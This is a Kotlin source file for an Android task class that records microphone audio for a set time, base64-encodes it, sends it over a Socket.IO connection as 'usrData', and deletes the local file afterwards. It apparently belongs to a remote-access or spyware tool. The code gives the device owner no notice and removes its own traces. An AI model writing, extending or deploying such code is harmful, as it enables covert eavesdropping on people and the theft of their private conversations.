package mr.suraj.tasks

import android.content.Context
import android.media.MediaRecorder
import android.os.Build
import android.util.Log
import io.socket.client.Socket
import mr.suraj.utils.Constants
import org.json.JSONObject
import java.io.File
import java.io.FileInputStream
import android.util.Base64
import java.text.SimpleDateFormat
import java.util.*
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import kotlinx.coroutines.delay

class AudioRecordingTask(
    private val ctx: Context,
    private val socket: Socket,
    private val duration: Int = 30 // seconds
) : BaseTask(ctx) {

    private var mediaRecorder: MediaRecorder? = null
    private var outputFile: File? = null

    suspend fun execute() = withContext(Dispatchers.IO) {
        try {
            startRecording()
            delay((duration * 1000).toLong())
            stopRecording()
            uploadAudio()
        } catch (e: Exception) {
            Log.e(Constants.tag, "Audio recording error: ${e.message}")
            sendError(e.message ?: "Unknown error")
        }
    }

    private fun startRecording() {
        try {
            val timestamp = SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(Date())
            val audioDir = File(ctx.getExternalFilesDir(null), "Audio")
            if (!audioDir.exists()) audioDir.mkdirs()
            
            outputFile = File(audioDir, "audio_$timestamp.m4a")

            mediaRecorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                MediaRecorder(ctx)
            } else {
                @Suppress("DEPRECATION")
                MediaRecorder()
            }

            mediaRecorder?.apply {
                setAudioSource(MediaRecorder.AudioSource.MIC)
                setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                setAudioEncodingBitRate(128000)
                setAudioSamplingRate(44100)
                setOutputFile(outputFile?.absolutePath)
                
                try {
                    prepare()
                    start()
                    Log.d(Constants.tag, "Audio recording started: ${outputFile?.absolutePath}")
                } catch (e: Exception) {
                    Log.e(Constants.tag, "Failed to start recording: ${e.message}")
                    throw e
                }
            }
        } catch (e: Exception) {
            Log.e(Constants.tag, "Error starting audio recording: ${e.message}")
            throw e
        }
    }

    private fun stopRecording() {
        try {
            mediaRecorder?.apply {
                stop()
                release()
            }
            mediaRecorder = null
            Log.d(Constants.tag, "Audio recording stopped")
        } catch (e: Exception) {
            Log.e(Constants.tag, "Error stopping recording: ${e.message}")
        }
    }

    private fun uploadAudio() {
        try {
            outputFile?.let { file ->
                if (file.exists() && file.length() > 0) {
                    val fileInputStream = FileInputStream(file)
                    val bytes = ByteArray(file.length().toInt())
                    fileInputStream.read(bytes)
                    fileInputStream.close()

                    val base64Audio = Base64.encodeToString(bytes, Base64.NO_WRAP)
                    
                    val data = JSONObject().apply {
                        put("dataType", "audio")
                        put("fileName", file.name)
                        put("fileSize", file.length())
                        put("duration", duration)
                        put("audioData", base64Audio)
                        put("timestamp", System.currentTimeMillis())
                    }

                    socket.emit("usrData", data)
                    Log.d(Constants.tag, "Audio uploaded: ${file.name}, size: ${file.length()} bytes")
                    
                    // Delete file after upload
                    file.delete()
                } else {
                    sendError("Audio file is empty or doesn't exist")
                }
            }
        } catch (e: Exception) {
            Log.e(Constants.tag, "Error uploading audio: ${e.message}")
            sendError(e.message ?: "Upload failed")
        }
    }

    private fun sendError(message: String) {
        val data = JSONObject().apply {
            put("dataType", "audio")
            put("error", message)
            put("timestamp", System.currentTimeMillis())
        }
        socket.emit("usrData", data)
    }
}
